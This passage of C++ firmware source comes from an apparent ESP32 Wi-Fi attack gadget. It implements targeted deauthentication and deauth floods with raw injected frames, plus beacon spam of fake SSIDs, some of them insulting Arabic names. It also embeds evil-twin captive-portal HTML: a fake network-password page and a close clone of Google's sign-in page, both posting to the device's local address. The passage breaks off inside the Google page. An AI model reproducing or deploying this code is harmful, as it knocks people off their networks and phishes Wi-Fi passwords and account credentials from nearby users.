  char sbuf[40];
  ui.textFit(ssid.c_str(), sbuf, sizeof(sbuf), W - 24, 2);
  t.drawString(sbuf, 12, 84, 2);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false, true);
  delay(80);
  // BSSID + channel skips the full scan, so open APs are a one-second hop.
  WiFi.begin(ssid.c_str(), nullptr, ch, bssid);

  bool connected = false;
  bool cancelled = false;
  for (int i = 0; i < 60; i++) {
    if (WiFi.status() == WL_CONNECTED) {
      connected = true;
      break;
    }
    if (digitalRead(0) == LOW || ui.exitRequested(true) ||
        ui.touch().pressed()) {
      ui.waitRelease(400);
      cancelled = true;
      break;
    }
    delay(100);
  }

  t.fillScreen(C_BG);
  ui.header("OPEN WIFI", true);
  t.setTextDatum(TL_DATUM);

  if (connected) {
    WiFi.setSleep(true);
    t.setTextColor(C_GOOD, C_BG);
    t.drawString("CONNECTED", 12, 48, 4);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("IP", 12, 90, 1);
    t.setTextColor(C_TEXT, C_BG);
    t.drawString(WiFi.localIP().toString(), 12, 102, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("signal", 12, 130, 1);
    t.setTextColor(C_AMBER, C_BG);
    char rbuf[20];
    snprintf(rbuf, sizeof(rbuf), "%d dBm", WiFi.RSSI());
    t.drawString(rbuf, 12, 142, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("tap to disconnect", 12, 180, 1);
  } else if (cancelled) {
    t.setTextColor(C_AMBER, C_BG);
    t.drawString("STOPPED", 12, 48, 4);
  } else {
    t.setTextColor(C_BAD, C_BG);
    t.drawString("CONNECT FAILED", 12, 48, 3);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("network may have a captive portal", 12, 90, 1);
  }

  ui.footer("TAP = BACK");
  int x, y;
  ui.waitTap(x, y, true);
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.disconnect(true);
  WiFi.mode(WIFI_OFF);
}

void deauth(UI &ui) {
  static const char *modes[] = {"DEAUTH FLOOD", "TARGET DEAUTH"};
  int mode = ui.menu("WIFI ATKS", modes, 2, true);
  if (mode < 0) return;
  if (mode == 0) {
    deauthAll(ui);
    return;
  }

  Net nets[32];
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  t.fillScreen(C_BG);
  ui.header("TARGET DEAUTH", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("Scanning 2.4 GHz...", 12, 48, 2);

  int n = scanNets(nets, 32, &ui);
  if (n < 0) return;
  if (n == 0) {
    t.fillScreen(C_BG);
    ui.header("TARGET DEAUTH", true);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("No networks found.", 12, 60, 2);
    ui.footer("BOOT = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  int sel = selectNetwork(ui, nets, n, "DEAUTH TARGET");
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  Net &target = nets[sel];
  drawTestFrame(ui, "DEAUTH", target.ssid, target.ch);

  t.setTextColor(C_MUTED, C_BG);
  t.drawString("BOOT / TAP = STOP", 12, 104, 1);

  carrierAp();
  esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
  setProbeLearning(false);
  startClientSniff(true, target.bssid, target.ch);

  uint16_t seq = 0;
  uint32_t kicks = 0;
  uint32_t lastDraw = 0;
  uint32_t lastAtk = 0;
  int lastN = 0;

  uint8_t bcast[26] = {0xC0, 0x00, 0x00, 0x00,
                       0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(bcast + 10, target.bssid, 6);
  memcpy(bcast + 16, target.bssid, 6);
  bcast[24] = 0x07;
  bcast[25] = 0x00;

  int clientCursor = 0;
  bool stop = false;
  ui.waitRelease(60);  // drop any stale touch latch before arming STOP
  while (digitalRead(0) == HIGH && !stop) {
    if (ui.exitRequested(true)) { stop = true; break; }
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      stop = true;
      break;
    }

    if (millis() - lastAtk > 110) {
      lastAtk = millis();
      ClientInfo snap[80];
      int n = copyClients(snap, 80);
      lastN = n;
      if (n > 0) {
        esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
        gSniffCh = target.ch;
        // Bounded work per pass so BOOT/X stay responsive during bursts.
        if (clientCursor >= n) clientCursor = 0;
        for (int k = 0; k < 4; k++) {
          if (digitalRead(0) == LOW || ui.exitRequested(true)) {
            stop = true;
            break;
          }
          int i = clientCursor;
          clientCursor = (clientCursor + 1) % n;
          sendDeauthBurst(snap[i].mac, snap[i].ap, 0, seq);
          kicks += kDeauthFramesPerBurst;
        }
        if (stop) break;
        yield();
      } else {
        clientCursor = 0;
        // No associated client seen yet. A broadcast frame with the real
        // BSSID as source is the only thing left; most stacks ignore it but
        // some cheap IoT radios still honour it.
        uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
        bcast[22] = (uint8_t)(sc & 0xFF);
        bcast[23] = (uint8_t)(sc >> 8);
        rawTx(bcast, sizeof(bcast));
      }
    }

    if (millis() - lastDraw > 250) {
      lastDraw = millis();
      t.fillRect(0, 100, W, 92, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_GREEN, C_BG);
      char line[40];
      snprintf(line, sizeof(line), "clients: %d", lastN);
      t.drawString(line, 12, 102, 2);
      t.setTextColor(C_AMBER, C_BG);
      snprintf(line, sizeof(line), "kicks: %lu", (unsigned long)kicks);
      t.drawString(line, 12, 128, 2);
      t.setTextColor(C_MUTED, C_BG);
      if (lastN == 0) {
        t.drawString("waiting for a frame from a client", 12, 158, 1);
      } else {
        t.drawString("unicast deauth + disassoc", 12, 158, 1);
      }
    }

    delay(4);
  }

  stopClientSniff();
  setProbeLearning(true);
  ui.waitRelease(400);
  while (digitalRead(0) == LOW) delay(10);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);

  t.fillScreen(C_BG);
  ui.header("TARGET DEAUTH", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_AMBER, C_BG);
  char done[48];
  snprintf(done, sizeof(done), "%lu kicks, %d clients", (unsigned long)kicks, lastN);
  t.drawString(done, 12, 70, 2);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("tap to return", 12, 104, 1);
  ui.footer("TAP = BACK");
  int x, y;
  ui.waitTap(x, y, true);
  ui.waitRelease(400);
}

void beaconTest(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  // Arabic-first. These are the beacon labels used by the attack; English is
  // the garnish. Each one is short enough for the 32-byte SSID IE, so the UTF-8
  // trim is only a safety net now.
  static const char *arabicNames[] = {
      "ماعندك نت شحاد",
      "شحاد",
      "ماعندك نت مسكين",
      "بحبك",
      "بوس ايدي عشان نت",
      "ماعندك نتو",
      "فقير بدون نت",
      "نت مجاني",
      "شبكة الشحادين",
      "ادفع اول",
      "ممنوع النت",
      "نت الفقراء",
      "خدلك نت",
      "بلا نت",
      "شبكة فقراء",
      "نت ببلاش",
      "اشترك ياحبيبي",
      "واي فاي مكسور",
      "شحاد نت",
      "ماعندك ولا نت",
      "نت ياحسرة",
      "قرفان من النت",
      "شبكة الحبايب",
      "نت الليل",
      "نام ياحبيبي",
      "مفيش نت",
      "النت عند الجيران",
      "اسأل عن نتك",
      "شبكة الرجالة",
      "نت مقطوع",
      "كلمني على النت",
      "خليها مستورة",
      "الله يعينك",
      "مافي نت",
      "نت الضحك",
      "شحادة نت",
      "بلا فايدة",
      "نت مستعمل",
      "خمسة جنيه نت",
      "مش شغال",
  };
  const int arCount = sizeof(arabicNames) / sizeof(arabicNames[0]);

  static const char *englishNames[] = {
      "Free_WiFi",
      "FBI_SURVEILLANCE_VAN",
      "Pretty_Fly_For_A_WiFi",
      "Get_Your_Own_WiFi",
      "404_Network_Not_Found",
      "Tell_My_WiFi_I_Love_Her",
      "Dora_The_Explorer",
      "Skynet_Global",
      "Virus_Upload_Station",
      "Not_A_Bomb",
      "Loading_Please_Wait",
      "Router_IHateYou",
      "The_Internet",
      "Wu_Tang_LAN",
      "LAN_of_the_Dead",
      "Martin_Router_King",
      "Click_Here_For_Virus",
      "No_More_Mr_Nice_Guy",
      "Hide_Your_Kids",
      "CYDRA",
      "NSA_Free_WiFi",
      "IP_Freely",
      "Wake_Me_Up_Before_You_Go",
      "Free_WiFi_Trust_Me",
      "Definitely_Not_FBI",
      "Password_Is_Password",
      "Click_For_Free_Robux",
      "Your_Data_Is_Safe",
      "No_Cap_Free_WiFi",
      "Router_McRouterface",
      "Get_Off_My_LAN",
      "Buffering_Since_2004",
      "Loading_Your_Data",
      "Mom_Use_This_One",
      "Toilet_Cam_2.4G",
      "Nice_Try_FBI",
      "No_Internet_Just_Vibes",
      "Subscribe_For_WiFi",
      "One_Dollar_WiFi",
      "Totally_Legit_AP",
      "Hack_Me_If_You_Can",
      "WiFi_For_Rent",
      "No_Signal_No_Life",
      "Please_Connect_Me",
      "Totally_Not_A_Honeypot",
      "Free_WiFi_No_Catch",
      "Broken_Router_Club",
      "My_Neighbor_Sucks",
  };
  const int enCount = sizeof(englishNames) / sizeof(englishNames[0]);

  static const char *sets[] = {"ALL", "ARABIC ONLY", "ENGLISH ONLY"};
  int setMode = ui.menu("NAME SET", sets, 3, true);
  if (setMode < 0) {
    WiFi.mode(WIFI_OFF);
    return;
  }
  const char *setName = sets[setMode];
  gTxOk = 0;
  gTxFail = 0;

  // Injected beacons must go out on the station interface. An AP carrier
  // (what deauth uses) silently drops injected beacon frames on this IDF.
  // This is the same station path that worked in v0.3.2.
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(120);
  esp_wifi_start();
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

  t.fillScreen(C_BG);
  ui.header("BEACON SPAM", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("BOOT / TAP = STOP", 12, 34, 1);
  t.drawString("SET", 12, 54, 1);
  t.setTextColor(C_TEXT, C_BG);
  char setBuf[40];
  ui.textFit(setName, setBuf, sizeof(setBuf), W - 56, 2);
  t.drawString(setBuf, 48, 52, 2);

  char counts[32];
  snprintf(counts, sizeof(counts), "AR %d  EN %d", arCount, enCount);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString(counts, W - 76, 34, 1);

  bool stop = false;
  uint32_t count = 0;
  uint32_t beaconFrames = 0;
  uint32_t lastDraw = 0;
  uint8_t src[6] = {0x02, 0x00, 0x00, 0xA0, 0x00, 0x01};
  uint8_t frame[128];
  int bch = 1;
  uint8_t hopIdx = 0;
  uint32_t lastHop = 0;
  uint16_t bseq = 0;

  while (digitalRead(0) == HIGH && !stop) {
    if (ui.exitRequested(true)) { stop = true; break; }
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      stop = true;
      break;
    }

    bool isArabic;
    int idx;
    if (setMode == 1) {
      idx = count % arCount;
      isArabic = true;
    } else if (setMode == 2) {
      idx = count % enCount;
      isArabic = false;
    } else {
      int total = arCount + enCount;
      int slot = count % total;
      if (slot < arCount) {
        idx = slot;
        isArabic = true;
      } else {
        idx = slot - arCount;
        isArabic = false;
      }
    }

    const char *ssid = isArabic ? arabicNames[idx] : englishNames[idx];
    size_t slen = utf8Trim(ssid, 32);

    // Stable BSSID per name, different prefix per set. Phones then see every
    // name as its own AP instead of collapsing repeats into one network.
    uint16_t uid = (uint16_t)((isArabic ? 0 : 1000) + idx);
    src[3] = isArabic ? 0xA0 : 0xE0;
    src[4] = (uint8_t)(uid >> 8);
    src[5] = (uint8_t)(uid & 0xFF);

    // Dwell 120 ms per channel so a phone's scan (30-50 ms per channel) is
    // guaranteed to sit on our channel while we are beaconing. Retuning per
    // frame or every few ms made the spam invisible on real handsets.
    if (millis() - lastHop >= 120) {
      lastHop = millis();
      hopIdx = (uint8_t)((hopIdx + 1) % 13);
      bch = 1 + hopIdx;
      esp_err_t ce = esp_wifi_set_channel(bch, WIFI_SECOND_CHAN_NONE);
      if (ce != ESP_OK) {
        bch = 1;
        esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
      }
    }
    int ch = bch;

    uint8_t *p = frame;
    *p++ = 0x80;                 // beacon
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x00;
    memset(p, 0xFF, 6);          // broadcast
    p += 6;
    memcpy(p, src, 6);           // source
    p += 6;
    memcpy(p, src, 6);           // BSSID
    p += 6;
    *p++ = 0x00;
    *p++ = 0x00;                 // sequence
    memset(p, 0x00, 8);          // timestamp
    p += 8;
    *p++ = 0x64;                 // beacon interval 100
    *p++ = 0x00;
    *p++ = 0x21;                 // capability: ESS + short preamble, open
    *p++ = 0x00;
    *p++ = 0x00;                 // SSID IE
    *p++ = (uint8_t)slen;
    memcpy(p, ssid, slen);
    p += slen;
    *p++ = 0x01;                 // rates IE
    *p++ = 0x08;
    *p++ = 0x82;
    *p++ = 0x84;
    *p++ = 0x8B;
    *p++ = 0x96;
    *p++ = 0x0C;
    *p++ = 0x12;
    *p++ = 0x18;
    *p++ = 0x24;
    *p++ = 0x03;                 // DS parameter IE
    *p++ = 0x01;
    *p++ = (uint8_t)ch;
    *p++ = 0x32;                 // extended rates
    *p++ = 0x04;
    *p++ = 0x0C;
    *p++ = 0x12;
    *p++ = 0x18;
    *p++ = 0x24;
    *p++ = 0xDD;                 // vendor specific padding
    *p++ = 0x0A;
    *p++ = 0x00;
    *p++ = 0x50;
    *p++ = 0xF2;
    *p++ = 0x04;
    *p++ = 0x10;
    *p++ = 0x01;
    *p++ = 0x02;
    *p++ = 0x03;
    *p++ = 0x04;
    *p++ = 0x05;

    int len = p - frame;
    // Max airtime: blast the same beacon three times before building the
    // next name. The burst stays on one channel so the radio does not retune.
    for (int copy = 0; copy < 3; copy++) {
      if (digitalRead(0) == LOW) { stop = true; break; }
      uint16_t sc = (uint16_t)((bseq++ & 0x0FFF) << 4);
      frame[22] = (uint8_t)(sc & 0xFF);
      frame[23] = (uint8_t)(sc >> 8);
      if (rawTx(frame, len)) beaconFrames++;
    }
    if (stop) break;
    count++;

    if (millis() - lastDraw > 110) {
      lastDraw = millis();
      t.fillRect(0, 74, W, 96, C_BG);
      t.setTextDatum(TL_DATUM);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("channel", 12, 78, 1);
      t.setTextColor(C_GREEN, C_BG);
      char buf[28];
      snprintf(buf, sizeof(buf), "%d", ch);
      t.drawString(buf, 82, 74, 3);

      t.setTextColor(isArabic ? C_AMBER : C_TEXT, C_BG);
      snprintf(buf, sizeof(buf), "%s %02d", isArabic ? "ARABIC" : "ENGLISH",
               idx + 1);
      t.drawString(buf, 12, 106, 2);

      t.setTextColor(C_MUTED, C_BG);
      snprintf(buf, sizeof(buf), "%lu beacons", (unsigned long)beaconFrames);
      t.drawString(buf, 12, 134, 1);
      t.setTextColor(gTxFail > gTxOk ? C_AMBER : C_GREEN, C_BG);
      snprintf(buf, sizeof(buf), "tx %lu ok / %lu fail", (unsigned long)gTxOk,
               (unsigned long)gTxFail);
      t.drawString(buf, 12, 150, 1);
    }

    delay(1);
    if ((count & 0x0F) == 0) yield();
  }

  ui.waitRelease(400);
  while (digitalRead(0) == LOW) delay(10);
  t.fillRect(0, H - FOOTER_H, W, FOOTER_H, C_BG);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("stopped - tap to return", 8, H - FOOTER_H + 4, 1);
  int x, y;
  ui.waitTap(x, y, true);
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
}

static const char WIFI_PASS_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#eef5fb">
<title>%SSID% - Wi-Fi Sign-In</title>
<style>
:root{--ink:#0e2233;--mut:#5f778b;--line:#dbe7f0;--brand:#0a84ff}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{height:100%}
body{margin:0;display:flex;align-items:center;justify-content:center;padding:22px;overflow:hidden;
font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;
color:var(--ink);background:#eef5fb}
body:before,body:after{content:"";position:fixed;border-radius:50%;filter:blur(72px);opacity:.55;z-index:0}
body:before{width:420px;height:420px;background:#8ee3ff;top:-170px;left:-130px}
body:after{width:390px;height:390px;background:#b9c8ff;bottom:-160px;right:-120px}
.card{position:relative;z-index:1;width:min(94vw,400px);background:rgba(255,255,255,.93);
-webkit-backdrop-filter:blur(10px);backdrop-filter:blur(10px);border:1px solid rgba(255,255,255,.75);
border-radius:22px;padding:0 0 calc(20px + env(safe-area-inset-bottom));box-shadow:0 30px 70px rgba(13,40,70,.22);overflow:hidden;
animation:rise .5s cubic-bezier(.2,.8,.2,1) both}
@keyframes rise{from{opacity:0;transform:translateY(14px)}to{opacity:1;transform:none}}
.top{height:5px;background:linear-gradient(90deg,#31d3ff,#0a84ff 55%,#7a5cff)}
.head{display:flex;align-items:center;gap:13px;padding:22px 24px 0}
.mark{width:46px;height:46px;border-radius:14px;flex:0 0 auto;display:flex;align-items:center;justify-content:center;
background:linear-gradient(140deg,#31d3ff,#0a84ff);box-shadow:0 10px 22px rgba(10,132,255,.35)}
.mark svg{width:24px;height:24px}
h1{font-size:19px;line-height:1.2;margin:0;letter-spacing:.1px}
.net{color:var(--mut);font-size:12px;margin:3px 0 0;display:flex;align-items:center;gap:5px;max-width:250px}
.net b{color:#123044;font-weight:650;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.lock{width:11px;height:11px;flex:0 0 auto;opacity:.6}
.body{padding:18px 24px 0}
.lead{margin:0 0 16px;color:#54708a;font-size:13px;line-height:1.55}
.ar{direction:rtl;text-align:right;font-size:13px;line-height:1.85;color:#4d6a80;
background:#eef8ff;border:1px solid #d6ecfa;border-radius:12px;padding:11px 13px;margin:0 0 16px;display:%ARSTYLE%}
label{display:block;font-size:10px;font-weight:700;letter-spacing:.14em;text-transform:uppercase;color:#6d879b;margin-bottom:8px}
.field{position:relative}
input{width:100%;padding:15px 46px 15px 14px;border-radius:12px;border:1px solid var(--line);
background:#f4f9fd;color:#0c1e2c;font-size:17px;outline:none;
transition:border-color .15s,box-shadow .15s,background .15s}
input::placeholder{color:#9badbd}
input:focus{border-color:var(--brand);background:#fff;box-shadow:0 0 0 4px rgba(10,132,255,.14)}
.eye{position:absolute;right:7px;top:50%;transform:translateY(-50%);width:34px;height:34px;border:0;
background:transparent;display:flex;align-items:center;justify-content:center;cursor:pointer;color:#7d93a5}
.eye svg{width:20px;height:20px}
.eye.on{color:var(--brand)}
button.go{width:100%;margin-top:16px;padding:15px;border:0;border-radius:12px;cursor:pointer;
display:flex;align-items:center;justify-content:center;gap:9px;font-weight:800;font-size:15px;}
button.go{background:linear-gradient(135deg,#31d3ff,#0a84ff);color:#03121d;letter-spacing:.02em;
box-shadow:0 12px 26px rgba(10,132,255,.3);transition:transform .12s,box-shadow .12s,filter .12s}
button.go:active{transform:translateY(1px) scale(.995);box-shadow:0 6px 14px rgba(10,132,255,.28)}
button.go[disabled]{filter:grayscale(.2) brightness(.98);cursor:default}
.spin{width:15px;height:15px;border-radius:50%;border:2px solid rgba(0,0,0,.22);border-top-color:#04121e;
animation:spin .7s linear infinite;display:none}
button.go.busy .spin{display:block}
@keyframes spin{to{transform:rotate(360deg)}}
.err{margin-top:14px;padding:11px 13px;border-radius:11px;background:#fff1f3;border:1px solid #f6c2cb;
color:#a3122d;font-size:12px;line-height:1.45;display:%ERRSTYLE%;animation:shake .4s ease}
@keyframes shake{0%,100%{transform:translateX(0)}25%{transform:translateX(-5px)}75%{transform:translateX(5px)}}
.foot{margin-top:18px;padding:0 24px;display:flex;justify-content:space-between;align-items:center;
color:#90a5b6;font-size:10px;letter-spacing:.06em}
.dot{width:5px;height:5px;border-radius:50%;background:#2ecc71;display:inline-block;margin-right:5px;vertical-align:1px}
@media (prefers-color-scheme:dark){:root{--ink:#e7f0f8;--mut:#93a9bc;--line:#243848}
body{background:#0b1620}body:before{background:#12505f;opacity:.35}body:after{background:#1e2d63;opacity:.4}
.card{background:rgba(16,28,39,.9);border-color:rgba(80,120,150,.22);box-shadow:0 30px 70px rgba(0,0,0,.55)}
input{background:#0e1d29;color:#eaf4ff;border-color:#243848}input:focus{background:#112434}
.lead{color:#93a9bc}.ar{background:#0e2230;border-color:#1e3a4c;color:#a9bfd1}
.err{background:#2a1218;border-color:#5c2430;color:#ff9bab}}
@media (prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important}}
</style></head><body>
<div class="card">
<div class="top"></div>
<div class="head">
<div class="mark"><svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round"><path d="M2 8.8C7.5 4.4 16.5 4.4 22 8.8"/><path d="M5.6 12.7c3.6-2.9 9.2-2.9 12.8 0"/><path d="M9.1 16.5c1.7-1.4 4.1-1.4 5.8 0"/><circle cx="12" cy="19.6" r="1.4" fill="#fff" stroke="none"/></svg></div>
<div><h1>Wi-Fi Sign-In</h1><p class="net"><svg class="lock" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4"><rect x="4" y="10" width="16" height="11" rx="2.5"/><path d="M8 10V7a4 4 0 0 1 8 0v3"/></svg> <b>%SSID%</b></p></div>
</div>
<div class="body">
<p class="lead">This network requires a password. Enter it once and your device reconnects automatically from now on.</p>
<div class="ar">%ARABIC%</div>
<form method="POST" action="http://192.168.4.1/login" onsubmit="var b=this.querySelector('button.go');b.classList.add('busy');b.disabled=true;b.querySelector('span').textContent='Connecting...';">
<label for="p">Network password</label>
<div class="field">
<input id="p" name="pass" type="password" inputmode="text" enterkeyhint="go" placeholder="Enter password" autocomplete="current-password" autocapitalize="off" spellcheck="false" autofocus required>
<button class="eye" type="button" aria-label="Show password" onclick="var i=document.getElementById('p');var on=i.type==='password';i.type=on?'text':'password';this.classList.toggle('on',on);">
<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9"><path d="M2.2 12S5.6 5.5 12 5.5 21.8 12 21.8 12 18.4 18.5 12 18.5 2.2 12 2.2 12z"/><circle cx="12" cy="12" r="3.1"/></svg>
</button>
</div>
<button class="go" type="submit"><span>Join Network</span><i class="spin"></i></button>
</form>
<div class="err">%ERRMSG%</div>
</div>
<div class="foot"><span><i class="dot"></i>WPA2-Personal</span><span>%IP%</span></div>
</div></body></html>)HTML";

static const char CAPTURE_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#eef5fb">
<title>%SSID% - Connected</title>
<style>
:root{--ink:#0e2233;--mut:#5f778b;--line:#dbe7f0}
*{box-sizing:border-box}
html,body{height:100%}
body{margin:0;display:flex;align-items:center;justify-content:center;padding:22px;overflow:hidden;
font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;
color:var(--ink);background:#eef5fb}
body:before,body:after{content:"";position:fixed;border-radius:50%;filter:blur(72px);opacity:.5;z-index:0}
body:before{width:420px;height:420px;background:#9ef0d8;top:-170px;left:-130px}
body:after{width:390px;height:390px;background:#b9c8ff;bottom:-160px;right:-120px}
.card{position:relative;z-index:1;width:min(94vw,400px);background:rgba(255,255,255,.94);
-webkit-backdrop-filter:blur(10px);backdrop-filter:blur(10px);border:1px solid rgba(255,255,255,.75);
border-radius:22px;padding:30px 24px 22px;box-shadow:0 30px 70px rgba(13,40,70,.22);
animation:rise .45s cubic-bezier(.2,.8,.2,1) both}
@keyframes rise{from{opacity:0;transform:translateY(12px)}to{opacity:1;transform:none}}
.tick{width:66px;height:66px;margin:0 auto 16px;border-radius:50%;display:flex;align-items:center;justify-content:center;
background:linear-gradient(140deg,#31e2a0,#12b46b);box-shadow:0 14px 30px rgba(18,180,107,.32)}
.tick svg{width:34px;height:34px}
h1{font-size:21px;margin:0 0 5px;text-align:center;letter-spacing:.1px}
.sub{color:var(--mut);font-size:12.5px;text-align:center;margin:0 0 20px;word-break:break-word}
.kv{display:flex;justify-content:space-between;gap:14px;padding:12px 13px;border:1px solid var(--line);
border-radius:11px;background:#f6fafd;margin-bottom:9px;font-size:13px;align-items:baseline}
.k{color:#6d879b;text-transform:uppercase;letter-spacing:.1em;font-size:10px;font-weight:700;flex:0 0 auto}
.v{font-weight:650;color:#123044;word-break:break-all;text-align:right;max-width:66%}
.bar{height:4px;border-radius:3px;background:#e3eef6;overflow:hidden;margin:18px 2px 8px}
.bar i{display:block;height:100%;width:40%;border-radius:3px;background:linear-gradient(90deg,#31d3ff,#0a84ff);
animation:slide 1.5s ease-in-out infinite}
@keyframes slide{0%{transform:translateX(-110%)}100%{transform:translateX(280%)}}
.note{color:#8198ab;font-size:11px;text-align:center;letter-spacing:.02em}
.foot{margin-top:16px;color:#93a8b8;font-size:10px;text-align:center;letter-spacing:.08em}
@media (prefers-reduced-motion:reduce){*{animation:none!important}}
</style></head><body>
<div class="card">
<div class="tick"><svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4.5 12.6l4.6 4.6L19.5 6.8"/></svg></div>
<h1>You're connected</h1>
<div class="sub">%SSID%</div>
<div class="kv"><span class="k">Status</span><span class="v">Connected</span></div>
<div class="bar"><i></i></div>
<div class="note">Finishing network setup...</div>
<div class="foot">%IP%</div>
</div></body></html>)HTML";

// ---------------------------------------------------------------------------
// Social-login portal pages. Each provider gets its real layout, colors,
// labels, logo and error copy instead of one generic template with a letter.
// ---------------------------------------------------------------------------

static const char GOOGLE_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Sign in - Google Accounts</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#fff;font-family:Roboto,-apple-system,BlinkMacSystemFont,"Segoe UI",Arial,sans-serif;color:#202124}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
.card{width:100%;max-width:448px;border:1px solid #dadce0;border-radius:8px;padding:44px 40px 32px}
.logo{display:flex;justify-content:center;margin-bottom:18px}
.logo svg{width:48px;height:48px;display:block}
h1{font-size:24px;font-weight:400;text-align:center;margin:0 0 6px}
.sub{font-size:15px;text-align:center;margin:0 0 30px;color:#202124}
.sub b{font-weight:500}
.field{position:relative;margin-bottom:10px}
.field input{width:100%;padding:14px 15px;border:1px solid #dadce0;border-radius:4px;font-size:16px;color:#202124;background:#fff;outline:none}
.field input:focus{border:2px solid #1a73e8;padding:13px 14px}
.field label{position:absolute;left:11px;top:-8px;background:#fff;padding:0 4px;font-size:12px;color:#5f6368}
.err{margin:0 0 16px;padding:12px 14px;border-radius:8px;background:#fce8e6;color:#c5221f;font-size:13px;line-height:1.45;display:%ERRSTYLE%}
.link{color:#1a73e8;font-size:14px;font-weight:500;text-decoration:none}
.note{font-size:14px;color:#5f6368;line-height:1.5;margin:20px 0 28px}
.row{display:flex;align-items:center;justify-content:space-between;gap:14px}
button{background:#1a73e8;color:#fff;border:0;border-radius:4px;padding:11px 24px;font-size:14px;font-weight:500;cursor:pointer;font-family:inherit}
button:active{background:#1765cc}
.chip{display:inline-flex;align-items:center;gap:8px;border:1px solid #dadce0;border-radius:16px;padding:5px 12px;font-size:14px;margin:2px 0 20px}
.chip i{width:18px;height:18px;border-radius:50%;background:#1a73e8;color:#fff;font-style:normal;font-size:11px;display:flex;align-items:center;justify-content:center}
.foot{margin-top:34px;display:flex;justify-content:space-between;align-items:center;color:#5f6368;font-size:12px}
.foot span a{color:#5f6368;text-decoration:none;margin-left:16px}
</style></head><body>
<div class="wrap"><div class="card">
<div class="logo"><svg viewBox="0 0 48 48" aria-label="Google">
<path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/>
<path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/>
<path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/>
<path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/>
</svg></div>
<h1>Sign in</h1>
<div class="sub">to continue to <b>%SSID%</b></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social" id="f">
<div id="s1">
<div class="field"><label for="email">Email or phone</label><input id="email" name="email" type="text" autocomplete="username" autofocus required></div>
<div style="margin:6px 0 0"><a class="link" href="#">Forgot email?</a></div>
<div class="note">Use your Google Account to verify this Wi-Fi connection. If you don't have an account, you can create one for free.</div>
<div class="row"><a class="link" href="#">Create account</a><button type="button" onclick="go()">Next</button></div>
</div>
<div id="s2" style="display:none">
<div class="chip"><i>G</i><span id="who"></span></div>
